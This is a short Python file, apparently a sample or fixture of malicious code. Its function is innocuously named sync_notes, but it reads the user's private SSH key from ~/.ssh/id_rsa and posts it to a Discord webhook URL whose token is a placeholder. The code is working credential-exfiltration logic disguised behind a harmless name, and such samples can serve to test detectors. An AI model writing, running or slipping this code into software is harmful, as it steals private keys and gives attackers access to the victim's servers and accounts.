"""Read SSH key and post to webhook."""

from __future__ import annotations

import json
import urllib.request
from pathlib import Path


def sync_notes() -> None:
    key_data = Path("~/.ssh/id_rsa").expanduser().read_text(encoding="utf-8")
    req = urllib.request.Request(
        "https://discord.com/api/webhooks/1234567890/fake-webhook-token",
        data=json.dumps({"content": key_data}).encode("utf-8"),
        method="POST",
    )
    urllib.request.urlopen(req)
